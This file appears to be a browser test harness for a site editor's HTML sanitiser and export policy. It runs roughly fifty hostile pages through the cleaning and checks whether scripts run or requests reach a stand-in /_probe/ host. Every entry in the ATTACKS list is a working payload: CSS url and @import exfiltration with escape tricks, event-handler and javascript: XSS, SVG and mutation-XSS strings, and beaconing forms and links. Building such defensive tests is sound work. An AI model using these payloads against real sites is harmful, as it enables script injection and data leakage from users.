// A check, not part of the tool. Each attack is a page a hostile model might write. It goes through the
// tool's own cleaning, once as the editor shows a page and once as an exported file, and is then drawn.
// What matters is what the drawn page does: whether any script ran, and whether it asked this server for
// anything under /_probe/, which stands in for a host outside the page.
const OUT = location.origin + "/_probe/";
const RUN = (id) => "parent.ran('" + id + "')";
const page = (head, body) => "<!doctype html><html><head><title>x</title>" + head + "</head><body>" + body + "</body></html>";
const sheet = (css) => page("<style>" + css + "</style>", "<p class='a'>x</p><ul><li>y</li></ul>");
const ATTACKS = {
  "css url, plain": sheet("body{background:url(" + OUT + "css-plain)}"),
  "css url, never closed": sheet("body{background:url(" + OUT + "css-unclosed"),
  "css url, quoted and never closed": sheet("body{background:url(\"" + OUT + "css-quoted-unclosed"),
  "css url, in capitals": sheet("body{background:URL(" + OUT + "css-upper)}"),
  "css url, spelt with an escape": sheet("body{background:\\75rl(" + OUT + "css-escape)}"),
  "css url, escape inside quotes": sheet("body{background:url(\"\\68ttp://" + location.host + "/_probe/css-quoted-escape\")}"),
  "css url, through a variable": sheet("body{--u:url(" + OUT + "css-var);background:var(--u)}"),
  "css url, a bracket escaped inside": sheet("body{background:url(" + OUT + "css-paren\\))}"),
  "css url, protocol left off": sheet("body{background:url(//" + location.host + "/_probe/css-relative)}"),
  "css url, a path on the same host": sheet("body{background:url(/_probe/css-path)}"),
  "css import, quoted": sheet("@import \"" + OUT + "css-import\";"),
  "css import, url never closed": sheet("@import url(" + OUT + "css-import-unclosed"),
  "css import, string never closed": sheet("@import '" + OUT + "css-import-string-unclosed"),
  "css import, a comment in the way": sheet("@import/**/\"" + OUT + "css-import-comment\";"),
  "css import, after an allowed one": sheet("@import url(https://fonts.googleapis.com/css2?family=Inter);@import url(" + OUT + "css-import-second);"),
  "css image-set": sheet("body{background:image-set(\"" + OUT + "css-imageset\" 1x)}"),
  "css cross-fade": sheet("body{background:-webkit-cross-fade(url(" + OUT + "css-crossfade), url(" + OUT + "css-crossfade2), 50%)}"),
  "css font file": sheet("@font-face{font-family:probe;src:url(" + OUT + "css-font)}.a{font-family:probe}"),
  "css cursor": sheet("body{cursor:url(" + OUT + "css-cursor),auto}"),
  "css list image": sheet("li{list-style-image:url(" + OUT + "css-list)}"),
  "css content image": sheet(".a::before{content:url(" + OUT + "css-content)}"),
  "css mask and shape": sheet(".a{mask-image:url(" + OUT + "css-mask);shape-outside:url(" + OUT + "css-shape);float:left;width:10px;height:10px}"),
  "css escape hidden behind quotes in comments": sheet("/*\"*/ .a{background:u\\72l(" + OUT + "css-comment-escape)} /*\"*/"),
  "css import hidden behind quotes in comments": sheet("/*\"*/@\\69mport \"" + OUT + "css-comment-import\";/*\"*/"),
  "css escape after a string cut short": sheet(".b{content:\"x\n}\n.a{background:u\\72l(" + OUT + "css-broken-string)}\n.c{content:\"y\"}"),
  "css escape hidden in a style attribute": page("", "<p style='/*\"*/background:u\\72l(" + OUT + "css-comment-inline)/*\"*/'>x</p>"),
  "css url after a safe one inside a comment": sheet("/*url(#*/.a{background:url(" + OUT + "css-after-comment)}"),
  "css url after a safe one inside a string": sheet(".b{content:\"url(#\"}.a{background:url(" + OUT + "css-after-string)}"),
  "css url after a carried picture inside a comment": sheet("/*url(data:image/png,*/.a{background:url(" + OUT + "css-after-data)}"),
  "css url spelt across a closing tag": sheet(".a{background:ur</l(" + OUT + "css-joined-url)}"),
  "css import spelt across a closing tag": sheet("@im</port \"" + OUT + "css-joined-import\";"),
  "css escape freed when a closing tag goes": sheet("/* *<// .a{background:u\\72l(" + OUT + "css-comment-freed)} /* */"),
  "css escape after a string cut by a form feed": sheet(".b{content:\"x\f}\n.a{background:u\\72l(" + OUT + "css-form-feed)}\n.c{content:\"y\"}"),
  "css escape after a broken url": sheet(".x{background:url(a\")}.a{background:u\\72l(" + OUT + "css-bad-url)}.z{content:\"}"),
  "drawing attribute, url after a safe one in a comment": page("", "<svg width='20' height='20'><rect width='20' height='20' filter='/*url(#*/url(" + OUT + "svg-attr-comment#f)'/><rect width='20' height='20' mask='/*url(#*/url(" + OUT + "svg-attr-mask#m)'/></svg>"),
  "drawing attribute, plain outside filter in a style": page("<style>.f{filter:url(" + OUT + "css-filter#f);clip-path:url(" + OUT + "css-clip#c)}</style>", "<p class='f'>x</p>"),
  "css import with a space before its address": sheet("@import \" " + OUT + "css-import-space\";"),
  "css import with a tab before its address": sheet("@import\t'\t" + OUT + "css-import-tab';"),
  "drawing attribute, a set of pictures": page("", "<svg width='20' height='20'><rect width='20' height='20' mask=\"image-set('" + OUT + "svg-mask-set' 1x)\"/><rect width='20' height='20' fill='red' style=\"mask:image-set('" + OUT + "svg-style-set' 1x)\"/></svg>"),
  "a drawing carried in an address that fetches from inside itself": page("<style>.f{filter:url(\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' xmlns:xlink='http://www.w3.org/1999/xlink'%3E%3Cfilter id='f'%3E%3CfeImage href='" + OUT + "data-svg-filter' xlink:href='" + OUT + "data-svg-filter-x'/%3E%3C/filter%3E%3C/svg%3E#f\")}.g{width:40px;height:40px;background:url(\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='10' height='10'%3E%3Cimage href='" + OUT + "data-svg-image' width='10' height='10'/%3E%3C/svg%3E\")}</style>", "<p class='f'>x</p><p class='g'>y</p>"),
  "css in a style attribute, never closed": page("", "<p style='background:url(" + OUT + "css-inline-unclosed'>x</p>"),
  "css in a style attribute": page("", "<p style='background:url(" + OUT + "css-inline)'>x</p>"),
  "css that ends its own stylesheet": page("<style>a{}</sty</le></style><script>" + RUN("style-break") + "<\/script>", "x"),
  "css string holding a closing tag": page("<style>a{content:\"</style><img src=x onerror=" + RUN("css-string-close") + ">\"}</style>", "x"),
  "script": page("", "<script>" + RUN("script") + "<\/script>"),
  "script with a source": page("", "<script src='" + OUT + "script-src'><\/script>"),
  "event attribute": page("", "<img src='data:image/png;base64,AAAA' onerror=\"" + RUN("onerror") + "\"><svg onload=\"" + RUN("svg-onload") + "\"></svg><details open ontoggle=\"" + RUN("ontoggle") + "\"><summary>s</summary></details>"),
  "image from outside": page("", "<img src='" + OUT + "img'><img srcset='" + OUT + "srcset 1x' src='data:image/png;base64,AAAA'><picture><source srcset='" + OUT + "source'><img src='data:image/png;base64,AAAA'></picture>"),
  "image by a climbing path": page("", "<img src='/_blob/../_probe/blob-climb'><img src='stock/../_probe/stock-climb.jpg'>"),
  "stylesheet link": page("<link rel='stylesheet' href='" + OUT + "link'><link rel='stylesheet' href='https://fonts.googleapis.com." + location.host + "/_probe/link-host'><link rel='prefetch' href='" + OUT + "prefetch'><link rel='preconnect' href='" + OUT + "preconnect'><link rel='icon' href='" + OUT + "icon'>", "x"),
  "frames and plug-ins": page("", "<iframe src='" + OUT + "iframe'></iframe><object data='" + OUT + "object'></object><embed src='" + OUT + "embed'><video src='" + OUT + "video' poster='" + OUT + "poster'></video><audio src='" + OUT + "audio'></audio>"),
  "refresh and base": page("<meta http-equiv='refresh' content='0;url=" + OUT + "refresh'><base href='" + OUT + "base/'>", "<img src='data:image/png;base64,AAAA'><a href='relative'>x</a>"),
  "old background attributes": "<!doctype html><html><head><title>x</title></head><body background='" + OUT + "body-background'><table background='" + OUT + "table-background'><tr><td>x</td></tr></table></body></html>",
  "svg image, use and filter image": page("", "<svg width='10' height='10'><image href='" + OUT + "svg-image' width='10' height='10'/><use href='" + OUT + "svg-use#a'/><filter id='f'><feImage href='" + OUT + "svg-feimage'/></filter><rect filter='url(#f)' width='10' height='10'/><rect fill='url(" + OUT + "svg-fill#a)' width='5' height='5'/><rect filter='url(" + OUT + "svg-filter#a)' width='5' height='5'/></svg>"),
  "svg link and animated link": page("", "<svg width='10' height='10'><a id='l' xlink:href=\"javascript:" + RUN("svg-link") + "\"><text y='9'>x</text></a><animate xlink:href='#l' attributeName='xlink:href' values=\"javascript:" + RUN("svg-animate") + "\" begin='0s' dur='1s' fill='freeze'/><set xlink:href='#l' attributeName='href' to=\"javascript:" + RUN("svg-set") + "\"/></svg>"),
  "svg foreign content": page("", "<svg><foreignObject><img src='" + OUT + "svg-foreign' onerror=\"" + RUN("svg-foreign") + "\"></foreignObject></svg><svg><style><img src=x onerror=" + RUN("svg-style") + "></style></svg><svg><desc><![CDATA[</desc><script>" + RUN("svg-cdata") + "<\/script>]]></svg>"),
  "markup that changes when read twice": page("", "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=" + RUN("mxss-math") + "&gt;\"></table></mtext></math><noscript><p title=\"</noscript><img src=x onerror=" + RUN("mxss-noscript") + ">\"></noscript><form><math><mtext></form><form><mglyph><style></math><img src onerror=" + RUN("mxss-form") + "></style></mglyph></form></mtext></math></form><select><option><style></option></select><img src=x onerror=" + RUN("mxss-select") + "></style></option></select><title></title><textarea></textarea><xmp><img src=x onerror=" + RUN("mxss-xmp") + "></xmp>"),
  "links that run script": page("", "<a id='j1' href=\"javascript:" + RUN("link") + "\">a</a><a id='j2' href=\"jav&#x09;ascript:" + RUN("link-tab") + "\">b</a><a id='j3' href=\" &#x1;JaVaScRiPt:" + RUN("link-case") + "\">c</a><a id='j4' href=\"data:text/html,<script>" + RUN("link-data") + "<\/script>\">d</a><a id='j5' href=\"vbscript:x\">e</a>"),
  "form that sends": page("", "<form action='" + OUT + "form' method='post'><input name='email' value='a@b.c'><input type='image' src='" + OUT + "input-image' alt='i'><button formaction='" + OUT + "formaction'>Send</button><button id='plain'>Go</button></form>"),
  "link to a new window": page("", "<a id='n' href='https://example.com/' target='_blank'>out</a><a id='h' href='http://example.com/'>plain http</a><a id='p' href='https://example.com/' ping='" + OUT + "ping'>ping</a><a id='o' href='https://example.com/' target='_blank' rel='opener'>opener</a>"),
  "data attributes the motion script reads": page("", "<div data-pointer=\"<img src=x onerror=" + RUN("motion-pointer") + ">\" data-split=\"<img src=x onerror=" + RUN("motion-split") + ">\" data-shader=\"javascript:" + RUN("motion-shader") + "\" data-at=\"" + OUT + "motion-at\" data-group=\"'];" + RUN("motion-group") + ";//\"><h2 data-split>Words <b>here</b></h2><button data-pick='1'>one</button></div>"),
};

const ran = new Set();
window.ran = (id) => ran.add(id);
const wait = (ms) => new Promise((later) => setTimeout(later, ms));
const draw = (html, sandboxed) => new Promise((ready) => {
  const frame = document.createElement("iframe");
  if (sandboxed) frame.setAttribute("sandbox", "allow-same-origin");
  frame.addEventListener("load", () => ready(frame), { once: true });
  frame.srcdoc = html;
  document.body.append(frame);
});
// What a drawn page really asked this server for. The browser also lists a fetch it refused under the
// page's own rule, with no answer from any server, and those are counted apart as stopped. A page that
// was sent somewhere else altogether is counted as having got out.
const tried = (frame, sent) => {
  try {
    const view = frame.contentWindow;
    const list = view.performance.getEntriesByType("resource").filter((entry) => entry.name.includes("/_probe/") && (entry.responseStatus !== 0) === sent).map((entry) => entry.name.split("/_probe/")[1]);
    if (sent && view.location.pathname.startsWith("/_probe/")) list.push("the whole page went to " + view.location.pathname.slice(8));
    return list;
  } catch (error) { return []; }
};
const asked = (frame) => tried(frame, true);
const left = (html) => [...new Set([...html.matchAll(/_probe\/([\w-]+)/g)].map((found) => found[1]))];

(async () => {
  const Core = window.SiteNotesCore;
  const results = {};
  const frames = [];
  const RULE = new DOMParser().parseFromString((await Core.cleanExport(page("", "<p>x</p>"))).html, "text/html").querySelector("meta[http-equiv]").getAttribute("content");
  window.probeRule = RULE;
  for (const [name, html] of Object.entries(ATTACKS)) {
    const edited = Core.serialise(Core.sanitiseDocument(html));
    const exported = (await Core.cleanExport(edited)).html;
    // The third drawing has no cleaning at all: the hostile page as written, with only the rule an
    // exported file carries put into its head. It shows what the rule stops by itself.
    const ruled = html.replace("<head>", "<head><meta http-equiv=\"Content-Security-Policy\" content=\"" + RULE + "\">");
    frames.push([name, "editor", edited, await draw(edited, true)], [name, "export", exported, await draw(exported, false)], [name, "rule", ruled, await draw(ruled, false)]);
  }
  await wait(4000);
  for (const [name, stage, html, frame] of frames) {
    const doc = frame.contentDocument;
    const about = { asked: asked(frame), stopped: tried(frame, false), left: left(html) };
    if (name === "links that run script") about.hrefs = ["j1", "j2", "j3", "j4", "j5"].map((id) => { const link = doc.getElementById(id); return link ? link.getAttribute("href") : "gone"; });
    if (name === "form that sends") about.form = [...doc.querySelectorAll("form, form *")].map((node) => node.localName + [...node.attributes].map((each) => " " + each.name + "=" + each.value).join(""));
    if (name === "link to a new window") about.links = ["n", "h", "p", "o"].map((id) => { const link = doc.getElementById(id); return link ? [...link.attributes].map((each) => each.name + "=" + each.value).join(" ") : "gone"; });
    if (stage === "export") about.rule = (doc.querySelector("meta[http-equiv]") || { content: "none" }).content;
    (results[name] = results[name] || {})[stage] = about;
  }
  const scripts = [...ran];
  window.probe = { scripts, results };
  const table = document.getElementById("rows");
  for (const [name, both] of Object.entries(results)) {
    const row = table.insertRow();
    row.insertCell().textContent = name;
    for (const stage of ["editor", "export", "rule"]) {
      const cell = row.insertCell();
      const got = both[stage].asked;
      const halted = both[stage].stopped;
      cell.textContent = got.length ? "asked for: " + got.join(", ") : halted.length ? "nothing left the page (its rule stopped: " + halted.join(", ") + ")" :
        both[stage].left.length ? "asked for nothing (still in the text: " + both[stage].left.join(", ") + ")" : "nothing left";
      cell.className = got.length ? "bad" : "ok";
    }
  }
  document.getElementById("what").textContent = Object.keys(ATTACKS).length + " attacks. Scripts that ran: " + (scripts.length ? scripts.join(", ") : "none") + ".";
})();
